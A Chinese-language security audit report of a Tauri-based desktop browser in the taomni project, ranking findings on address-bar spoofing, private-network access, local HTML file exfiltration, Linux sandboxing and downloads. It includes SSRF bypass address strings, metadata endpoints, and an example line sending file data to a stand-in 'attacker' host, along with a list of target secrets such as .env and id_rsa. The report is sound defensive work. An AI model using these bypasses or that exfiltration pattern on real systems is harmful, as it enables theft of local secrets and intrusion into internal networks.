# tao-browser 安全审计报告

- 基线：taomni `main @ 2cda7afb1`（PR #1006），2026-12-19 拉取远程 main 并切换到 main 后审计
- 范围：`src-tauri/src/browser/`（Rust 约 7.2 万行）+ `src/components/browser/` + `src/lib/browser/`；代码中无 `tao-browser` 命名，指桌面浏览器实现
- 方法：五条线并行静态审计（IPC 隔离 / 网络隐私 / 下载 / 本地 HTML / 三平台引擎），关键证据经主审复核。**未做真机 PoC**；涉及引擎默认行为处已标注，定级前建议实机验证
- 对照基线：Chrome / Edge / Firefox

## 总体判断

隔离架构是对的：远程页跑在原生视图、无桥、无注入脚本，碰不到 Tauri IPC；TLS 证书错误三平台一律失败、无放行；权限（摄像头/麦克风/定位/通知）默认全拒；代理 fail-closed、本地转发代理有随机令牌且只绑回环；下载必弹保存对话框、不自动打开/执行、原子发布。问题集中在导航准入与地址栏一致性、私有网络访问、本地 HTML 网络边界、Linux 沙箱，以及整层缺失的反钓鱼/下载信誉体系。无 Critical（无远程网页直达任意文件覆盖或代码执行）。

## 高危（High）

### H1 地址栏伪装：userinfo / 超长 URL 导航放行，地址栏停留在旧地址
- 证据：页面内导航准入 `platform/decide.rs:86-115` 对 http/https 只查保留地址，不查 userinfo/长度；地址栏入口 `policy.rs:27-57` 却拒绝 credentials 与 >16384 长度。导航发生后，状态事件被 `validate_target_url`/`validate_web_url` 过滤丢弃（`session_driver.rs:107,180,206,344-352`），地址栏 `pendingUrl ?? committedUrl` 不更新（`BrowserAddressBar.tsx:61`），而标题无条件更新（`session_driver.rs:318-343`）。
- 利用：用户在 `https://bank.example` 点击或被 302/表单 POST 到 `https://bank.example@evil.example/login`，evil 页真实加载、标题变银行登录页，地址栏仍显示 bank.example；历史不记录、checkpoint 仍是旧 URL。空白标签同理。
- 影响：地址栏完整性失效，钓鱼面；Basic 凭据顺带发给目标站。Chrome/Edge/Firefox 剥离 userinfo 并显示真实 host，地址栏永远与文档一致。
- 备注：各引擎 delegate 回报 URI 是否保留 userinfo 需运行时验证（WebView2 若剥离则 Windows 表现不同），代码层不一致确定。修复：`classify_navigation_url` 与 `validate_web_url` 同严，事件过滤失败应 cancel/报错而非静默丢弃。

### H2 无私有/本地网络访问（PNA/LNA）防护，保留地址字符串黑名单可绕过
- 证据：唯一防护 `policy.rs:66-100` `is_reserved_address`：固定名单（tauri/ipc/asset/taomni-*.localhost、169.254.169.254、metadata.google.internal）+ loopback 保留端口（默认仅 1980）。无 IP 段判定（10/8、172.16/12、192.168/16、100.64/10、fd00::/8、fe80::/10 全放行）、无 DNS 解析后 IP 校验、无发起方概念。
- 绕过写法：`http://[::ffff:7f00:1]:1980/`、`http://foo.localhost:1980/`（任意 *.localhost 解析到回环）、`http://0.0.0.0:1980/`、`http://[::]:1980/`；未覆盖元数据地址 169.254.170.2、100.100.100.200、fd00:ec2::254、metadata.google。DNS rebinding 完全不在判定内。
- 子资源拦截三平台不一：Windows 请求前拦（`windows/handlers.rs:515-560`，仅保留名单）；Linux 响应阶段才拦（`linux/view/network.rs:118-160`），状态改变型 GET 已生效；macOS 只有导航响应检查（`macos/delegates.rs:240,514-550`），fetch/XHR/img/WebSocket 子资源无拦截。
- 利用：任意公网站点 `<img>`/表单/`fetch(no-cors)` 打 `192.168.1.1`、路由器、NAS、本机 dev 服务（盲 SSRF + 端口扫描时序）；顶层导航到元数据变体可把凭据显示并写入历史。CORS 挡读响应，挡不住状态变更请求。
- 影响/定级：远程网页为攻击者、无需交互；Linux（WebKitGTK 无 PNA 等价物）最高，Windows Chromium 内核 PNA 可能部分缓解。用户主动输内网/localhost 是开发者浏览器预期功能，问题在公网来源未做区分。Chrome/Edge 有 PNA 预检 + LNA 权限，Firefox 有本地网络限制与 rebinding 防护。

### H3 本地 HTML：iframe 自导航绕过「网络已阻止」，可外泄同目录文件
- 证据：脚本默认开（`model/state.rs:237`）；UI 明示「网络请求已阻止 · 本地资源（同目录及子目录）可读取」（`browserZhCNLocale.ts:625`），设置页称脚本「无法访问你的文件」（:531）。隔离只有 iframe `sandbox="allow-scripts"`（`LocalHtmlStage.tsx:42`）+ CSP（`local/document.rs:23-29`），两者都不禁 frame 自导航；桥只拦点击与 window.open（`local/html_bridge.js:52-64`），不拦 `location` 赋值、动态 meta refresh、auxclick；主窗口无 `on_navigation`（`lib.rs:251-262`、`windowing/live_window.rs:78-135` 只有 on_page_load/on_new_window，on_navigation 仅在子窗口 :106）。读文件链：grant 根为入口文件父目录（`local/grant.rs:362-371`），`fetch('secret.txt')` 经桥放行（`html_network_bridge.js:9`），`serve_resource` 对根内任意相对路径开文件（`local/protocol.rs:142-148`），响应带 `Access-Control-Allow-Origin: null` 可读体，单文件上限 64 MiB、任意扩展名。
- 利用：打开恶意本地 HTML（下载报告/附件/解压包页面），脚本 fetch 同目录及子目录猜名文件（`.env`、`id_rsa`、`.git/config`；HTML 在家目录则根即家目录，`.ssh/`、`.aws/` 在范围内）→ `location.href='https://attacker/?d='+data` 外泄，无确认弹窗、不受网络开关约束。变体：自导航到 loopback 发 GET CSRF；WebRTC TURN/STUN 外泄（主 webview 未禁用）；动态 innerHTML 插入 dns-prefetch（不受 CSP 约束）。
- 定级：需用户主动打开恶意文件，非远程 drive-by，故 High 非 Critical；但脚本默认开、打开即执行、无警告、与 UI 承诺直接矛盾。Chrome file:// 每文件 opaque origin 读不到兄弟文本且从不承诺断网；Firefox 目录 origin 读范围相近但不承诺断网。taomni 读范围取 Firefox 档、承诺取断网档、实际连导航都没拦。
- 修复方向：主 webview 导航拦截（子 frame 只允许 token root 内）或移入独立原生 webview 用 decide-policy；同时处理 WebRTC 与 dns-prefetch。仅靠 CSP/JS 桥补不上自导航。

### H4（加固缺口）Linux：WebKitGTK bubblewrap 沙箱未启用，跨站进程交换默认关
- 证据：`linux/state.rs:481-483` 建 WebContext 只设 automation/spellcheck；全仓无 `set_sandbox_enabled`/`WEBKIT_FORCE_SANDBOX`/`add_path_to_sandbox`，无 process-swap-on-cross-site-navigation。依赖 webkit2gtk-4.1 API（`Cargo.toml:514` `webkit2gtk = "=2.0.2"`，v2_38 特性）；4.1 下沙箱默认关须显式启用，6.0（GTK4）才强制，PSON 同理（WebKitGTK 迁移文档明示）。
- 影响：三平台唯一「渲染器失陷 = 用户级完全失陷」：恶意页利用 WebKit 渲染器漏洞 → Web 进程以当前用户身份无 namespace/seccomp 运行 → 直读用户文件（taomni 同目录下 SSH/Vault/插件数据）。无 PSON 时跨站导航可留在同一 Web 进程，站点隔离弱于 Chrome Site Isolation / Firefox Fission。Windows（LowIL/AppContainer）、macOS（WebContent 系统沙箱）反而有。
- 定级：需先有渲染器漏洞，故加固缺口 High。

## 中危（Medium）

### M1 反钓鱼/下载信誉整层缺失：Windows 主动关 SmartScreen + 无 MOTW/quarantine + 危险类型零警告
- 证据：`windows/environment.rs:83` 固定 `--disable-features=msWebOOUI,msPdfOOUI,msSmartScreenProtection`（与 wry 给可信 shell 的默认值逐字相同，复制到通用浏览器不合理）；Linux 无 Safe Browsing 等价物，macOS 靠 WKWebView 欺诈警告默认开（最好）。下载无危险扩展名/MIME 判断与警告（`download/offers.rs:115-291` 只校验 URL/方法/状态/MIME 存在性；`policy.rs:464-502` 净化对扩展名零审查，`invoice.pdf.exe`/`.scr/.lnk/.hta/.ps1/.msi/.jar/.desktop/.pkg` 原样放行）；来源打标 `download/publish.rs:511-557` Linux 只写自定义 xattr，Windows/macOS 显式 no-op，全仓无 `Zone.Identifier`/`com.apple.quarantine` 写入。
- 影响：钓鱼站/恶意下载零拦截；下载落盘无 MOTW，用户日后双击 Windows 不弹「来自 Internet」警告、SmartScreen 信誉不触发；macOS 无 quarantine，Gatekeeper 首次运行评估不触发。缓解：不自动打开、必弹保存对话框、Unix 无执行位。
- 基线：Chrome Safe Browsing + MOTW/quarantine；Edge SmartScreen + MOTW；Firefox 写标记并提示可执行类型；Safari 写 quarantine。

### M2 Windows/macOS 未禁用 WebRTC，代理模式下真实 IP 泄漏
- 证据：Linux 明确 `set_enable_webrtc(false)` 并注释 UDP/STUN 可绕 HTTP 代理（`linux/view/mod.rs:123-127`）；Windows 参数与设置无 WebRTC/IP-handling 策略（`windows/environment.rs:81-96`、`windows/view.rs:128-161`），macOS `build_webview` 无限制（`macos/view.rs:113-135`）。媒体权限全拒不影响 RTCPeerConnection ICE 收集。
- 利用：配置 custom/app 代理的用户访问任意页，页面建 PeerConnection 向攻击者 STUN 发 UDP，拿到真实公网 IP（及局域网候选），击穿「显式出口、失败关闭」承诺。Linux 已防，证明是遗漏。Chrome 有 IP handling policy，Firefox 有 proxy_only 选项。

### M3 下载 Core 重放路径绕过浏览器网络策略（重定向降级/私网 + DNS rebinding）
- 证据：匿名 GET 取消引擎响应后用裸 reqwest 重发。`download/http.rs:92-103` 重定向守卫只查 scheme/无 userinfo/保留名单，不查 https→http 降级、跨源、私网/loopback 其他端口；`download/transfer.rs:285-324` 先走完整条重定向链后才比对 final URL，不一致只丢 body，请求副作用已发生；续传 Range/If-Range（强 ETag）带给重定向目标。重放客户端无 HSTS、无混合内容/PNA（`InterceptionFacts` 甚至不含发起方 origin）。DNS 只校验字面主机名、无解析后 IP 校验不钉 IP（`http.rs:54-68`）。
- 利用：源站首请求匿名 200 过 classify，用户选路径后源站凭 UA 差异（`Taomni/...; managed-download`）、无 Cookie、计数等信号在重放时 302 到 `127.0.0.1:<内部端口>`/内网，Core 跟随发 GET（每次恢复/重试再打）；或 TTL=0 rebinding：首解析公网、重放/续传解析到 127.0.0.1/元数据，final URL 字符串未变，内网响应体正常写盘发布。
- 基线：主流浏览器下载就是原响应，无重放这一步，引擎网络栈自带 HSTS/PNA。修复：逐跳发出前校验、拒降级与私网（字面+解析后 IP）、钉 IP，或收窄 ManagedGet 适用面。

### M4 macOS 清除站点数据假成功（特定时序）
- 证据：`macos/environment.rs:370-430` `clear_site_data`：`live=false && existing=None` 时整块跳过、删持久 store 分支要求 `existing.is_some()`（:403），直接 Ok。持久数据在 macOS 14+ WebKit identifier store 中，进程重启后 store 对象不存在、磁盘数据仍在；清除流程只 `ensure_engine` 不建 store（`service_prefs.rs:440-470`、`service/engine.rs:16-110`），还会清重试标记不补删。
- 场景：重启应用 → 未开过浏览器标签 → 设置里清除站点数据 → 提示成功，实际 Cookie/登录态全在，下次打开原样恢复。Linux/Windows 无此问题。主流浏览器清除作用于磁盘 profile，不依赖本次进程状态。

### M5 `browser-*` 最小 capability 对自定义命令无效，shell 窗口无权限隔离（设计缺陷）
- 证据：`capabilities/browser.json` 宣称 detached shell 仅 core 事件/窗口权限；但 Tauri 2 ACL 只约束 plugin/core 命令，应用自定义命令在无 App ACL manifest 时对所有本地源窗口开放（本地 tauri 2.12 源码 `webview/mod.rs:2081-2085`）。本仓 `build.rs` 无 `AppManifest::commands`（`new_without_app_manifest` 是 Windows exe manifest，非此物）；`lib.rs:293` 全局 invoke_handler；`tauri.conf.json:14` `withGlobalTauri: true`。多数命令不查调用窗口；`is_trusted_shell_label` 还把 `plugin-*` 列为可信 shell（`service.rs:420-422`），插件渲染器可调浏览器命令含按路径授权的 `browser_local_grant`。
- 影响：远程网页不能直接利用（无桥）。前提是 shell 侧 JS 执行：shell XSS、插件渲染器攻陷、本地 HTML 沙盒逃逸任一发生，browser-* 窗口即可 invoke 终端/文件等全部命令，最小权限不提供纵深防御。Chrome WebUI/扩展页与渲染器严格分权。修复：App ACL manifest 按窗口分权，或命令分发层 label 白名单；至少修正 browser.json 描述免误导。

### M6 本地 HTML grant 根 = 整个父目录子树 + 脚本默认开（与 H3 同源）
- `local/grant.rs:357-371` 非临时来源一律父目录为根、子目录递归、无扩展名/敏感名过滤（`.env` 被 mime 表映射 text/plain），无目录枚举但可猜名批量试。临时来源已证明单文件模型可行。横幅披露了可读范围，设置页文案却称无法访问文件，用户心智被带偏。建议敏感路径 denylist（`.ssh/`、`.aws/`、`.git/`、`.env*`、私钥扩展名）、根为家目录/系统目录时收窄或警告、或脚本默认关。

### M7 本地 HTML 网络开启后 `_net/` 可 SSRF 读 loopback/LAN/元数据变体
- `local/transport.rs:24-30` 只叠加弱保留名单；`viewer/network.rs:60-85` 放行私网且测试断言 `http://127.0.0.1:9/ok` 合法。用户逐标签点「允许网络」（文案是「外部网络请求」）后，页面可读 Docker 2375、Ollama 11434、Jupyter、路由器、元数据变体响应（GET-only、无凭据头），含 DNS rebinding。原生传输绕 CORS 是设计所需，但未补私网过滤，等于让掉 PNA 防线；与外链弹窗拒绝 localhost 的分类不一致。若为本地开发预留，确认文案应明示可达本机/内网。

## 中低 / 低危（择要）

- **第三方 Cookie/跟踪防护无显式策略**（中低）：全仓无 cookie accept policy/ITP 设置；Linux WebKitGTK 默认接受第三方 Cookie 无 ITP 最弱，macOS 靠默认 ITP，Windows 靠 Chromium 默认、Edge Tracking Prevention 不在 WebView2 内。Firefox Total Cookie Protection / Safari ITP / Edge Balanced 为基线。
- **无隐私/无痕模式**（低中）：三端站点数据均持久化（Linux `is_ephemeral(false)`），所有浏览写历史（30 天）/Cookie/缓存/checkpoint。
- **无 DoH；新 profile 默认直连绕过应用代理**（低中）：`model/state.rs:202-210` 默认 `none` 为有意 opt-out，但用户易以为应用代理开启即浏览器走代理，地址栏不常驻显示出口状态。
- **静态加密密钥与数据同目录**（低中）：历史/checkpoint AEAD 实现正确，但 32 字节密钥明文放同一 profile `browser/private/key`（`crypto.rs:1-9`），拿到 profile 目录（备份/云同步/跨机拷贝）即可解密；Chrome DPAPI/macOS Keychain 绑定本机账户。Linux cookies.sqlite 明文；书签明文进备份；`history.rs:58-65` site_hash 无盐 SHA-256 可字典反查。Windows 密钥文件无 DACL、目录权限不收紧；journal 信封 updatedAt 不在 AAD、无防回滚，旧密文可整体重放复活任务。
- **清除非取证级**（低）：历史普通 DELETE 无 secure_delete/VACUUM、密钥不轮换；`corrupted_records` 只进不出、清除也不删。
- **HTTP 降级与站点身份 UI**（低）：显式 http 直放行无 HTTPS 升级；地址栏仅 HTTP 显示 Not secure，HTTPS 无证书查看入口；TLS 错误页提供「系统浏览器打开」把放行决策外包。正面：裸域名默认补 https、IDN 以 punycode 显示。
- **下载文件名 bidi/零宽字符不净化**（中低）：`policy.rs:471-475` 只滤 Cc 控制字符，U+202E 等 Cf 格式字符保留，`invoice\u202Efdp.exe` 可视觉欺骗；Chromium/Firefox 均剥离。
- **保存对话框无来源 host、多 offer 并发弹框**（中低）：offer 不带 host/URL（`model/download.rs:176-187`），多个保存框同时弹且无来源标识；主流浏览器下载 UI 展示来源域名。
- **`download.choose` 路径与 overwrite 由渲染进程传入**（中低）：`model/action.rs:384-391`、`session_data.rs:158-186` 只查 owner 窗口，传 `overwrite=true` 即跳过覆盖确认，后端无用户确认证明；远程不可达，shell JS 执行前提。修复便宜：后端忽略入参 overwrite。
- **磁盘填满**（中低）：确认前引擎已落盘临时文件、offer 无数量上限、chunked 无限流、无空间预检/并发配额（TTL 120 秒窗口内可写满）。
- **Windows partial 打开不防 symlink/junction**（中低）：`open_no_follow` 仅 Unix O_NOFOLLOW（`download/publish.rs:263-271`），Windows inspect→open 两步 TOCTOU，本地有写权限者可换链截断/追加目标文件；最终 target 有身份校验不被覆盖。覆盖确认只绑路径不绑文件身份（低）；Windows 文件身份只有 len+mtime。
- **「匿名」判定可绕过**（中低）：one-time 参数名只匹配 36 个精确名，签名/一次性 URL 被重放消费两次；四重证据（MIME/size/ETag/digest）皆无时同 MIME 任意内容静默发布，offer 元数据与落盘字节脱钩。
- **断点续传弱校验拼接**（中低）：无/弱校验器时仅凭总长度 append，同长度替换可拼混合文件发布。
- **Windows 外部协议同意框不显示目标 URI，`vscode:` 在白名单**（中低）：白名单 mailto/tel/zoommtg/weixin/dingtalk/vscode + 手势同意流程扎实，但同意框只显示 origin 与 scheme（`PopupConsent.tsx:40-41`），弹窗同意同样不显示目标 URL；Linux/macOS 一律拦截更严。
- **shell 窗口无导航锁定**（低中）：main 与 browser-* 均未设 on_navigation，shell 内导航触发点可把主窗口带到远程站点（ACL 拒远程源命令不至 RCE，但 clipboard access 随行、UI 被劫持无恢复）。
- **钓鱼面 UI**（低）：无链接悬停预览（Windows 显式关状态栏）、域名不强调、Linux 全屏无退出提示、Windows/Linux 脚本弹窗走原生对话框可仿冒（macOS 抑制最严）、有声自动播放 macOS/Linux 默认放行。
- **引擎版本无下限**（中）：Linux 任意 2.x WebKitGTK 放行、Windows 只判 runtime 存在、macOS 14.x 任意小版本；过期引擎静默运行无警告。绑定层精确锁定（webview2-com =0.39.1、webkit2gtk =2.0.2、wry vendored 0.57.0），上游修复不随 cargo update 流入。引擎更新外包系统（WebView2 Evergreen / WKWebView 随 macOS / WebKitGTK 随发行版），补丁速度天然慢于主流浏览器自更新，属结构性差距。
- **平台不一致**（低）：Windows 文件选择器放行、macOS/Linux 全拒（拖放三端均可绕）；安全设置失败 fail-open 静默继续（Windows `view.rs:128-161`、Linux settings 为 None 跳过硬化）；UA 未定制可识别嵌入式 WebView 与引擎版本；无内容拦截/扩展/站点级控制（JS 开关、Cookie 控制）。
- **本地 HTML 其余**（低）：macOS loopback 纯 bearer token + `ACAO: null`，token 泄漏后任意沙盒 iframe 可读（token UUIDv4、轮换/撤销齐备）；本地资源读与桥消息无限流可耗资源刷 UI；外链分类放行 0.0.0.0/[::]/LAN 进确认弹窗。
- **snapshot 跨窗口暴露**（低）：下载 snapshot 不按窗口过滤含完整 target_path，simple/reveal 无 owner 校验，owner 模型只执行一半。

## 查过确认没问题的关键项

- **远程页触达 IPC：不能。** 三平台原生视图、无 script message handler/host object/初始化脚本/自定义协议暴露；前端只上报矩形不嵌 iframe。
- **scheme 白名单**：导航仅 http/https + about:blank/srcdoc；file/data/javascript/blob/tauri/asset/ipc/chrome/view-source 等全拦，子框架 data/blob 一并拦（比 Chrome 严）。blob/data/file 下载一律拒绝（fail-closed，Web 应用导出不可用，产品需确认是否有意）。
- **弹窗**：Linux/macOS 脚本 window.open 全拦，链接新窗口转标签无 opener；Windows 有手势/同意/限流/过期。权限默认全拒比 Chrome 询问更严；DevTools 网页不可触发。
- **TLS**：三平台证书错误一律失败、无继续访问、无按域名例外，比 Chrome 严（自签站点只能走系统浏览器出口）。下载通道同。
- **代理**：本地转发只绑 127.0.0.1 随机端口、peer 回环校验、每请求随机令牌、令牌不进 URL/日志、剥离入站 Proxy-Authorization；凭据只存 vault: 引用；失败 fail-closed 不回退直连；直连显式关系统/环境代理；SOCKS5/HTTP 代理远程解析无本地 DNS 泄漏。
- **下载主干**：路径穿越/绝对路径/UNC/ADS/保留名/隐藏文件净化完整；覆盖默认先确认、publish 身份比对、Linux renameat2 NOREPLACE；partial 同目录 0600 无执行位、sync 后验哈希才 rename；引擎临时文件 UUID 名私有目录；重放不带站点凭据；classify 保守（非 GET/带凭据/Set-Cookie/重定向等全走 EngineManaged 或 Reject）；journal AEAD+AAD、恢复不自动联网/发布。
- **本地 HTML 文件边界**：路径解码逐段拒绝穿越与嵌套编码；ScopedRoot Unix openat O_NOFOLLOW 逐段、Windows pin 父目录+reparse 检查；grant 一次性 60 秒 TTL 绑 owner/profile/文件 identity；token UUIDv4 轮换撤销、不落盘；CSP 双份 default-src none、opaque origin 隔离；桥只暴露四种 postMessage kind、父端校验 source+token+白名单；远程页反向访问预览协议三重挡。
- **数据隔离**：站点数据按 profile 隔离与 shell 分开；历史/checkpoint 加密、排除备份、30 天过期；地址栏建议不外发；搜索模板强制 HTTPS 拒保留地址。

## 未覆盖 / 需实机验证

- 未做三平台真机 PoC：H1 各引擎 delegate URI 形态、H2 子资源内网触达与 PNA 实际表现、H3 自导航/WebRTC/dns-prefetch 各引擎行为、M2 WebRTC 泄漏、M4 macOS 清除后登录态、H4 沙箱实际状态、SmartScreen 测试页。
- 引擎内核 CVE 未逐项核查（仅版本事实）；Vault 内部、插件协议与插件渲染器权限、shell 各渲染面 XSS、DOMPurify 版本级 mXSS 不在本次范围。

## 修复优先级建议

1. H1：导航准入与地址栏校验同严，事件过滤失败显式处理。
2. H3+M6：本地 HTML 子 frame 导航拦截（或移入原生 webview）、敏感路径 denylist / 脚本默认关、修正 UI 文案；M7 同步私网过滤与文案明示。
3. H2+M3：按发起方地址空间做 PNA 准入（public→private/loopback 拒/预检），补齐名单绕过项，Linux 拦截前移请求阶段；下载重放逐跳校验+解析后 IP 校验。
4. H4：Linux 启用 bubblewrap 沙箱与跨站进程交换（或评估迁 webkitgtk-6.0）。
5. M1：恢复 SmartScreen 或自建信誉/警告；发布写 MOTW/quarantine/xdg origin；危险扩展名警告 + 保存框显示来源 host；剥离 bidi 字符。
6. M2：Windows/macOS 禁 WebRTC 或设 IP handling 策略（与 Linux 对齐）。
7. M4：macOS 清除在无 store 对象时仍删 identifier store，失败不报成功。
8. M5：App ACL manifest 或命令层 label 白名单；shell 导航锁定。
9. 其余：download.choose 忽略 overwrite、offer/落盘配额、Windows DACL 与 partial no-follow、引擎版本下限警告、第三方 Cookie 策略与无痕模式排期。
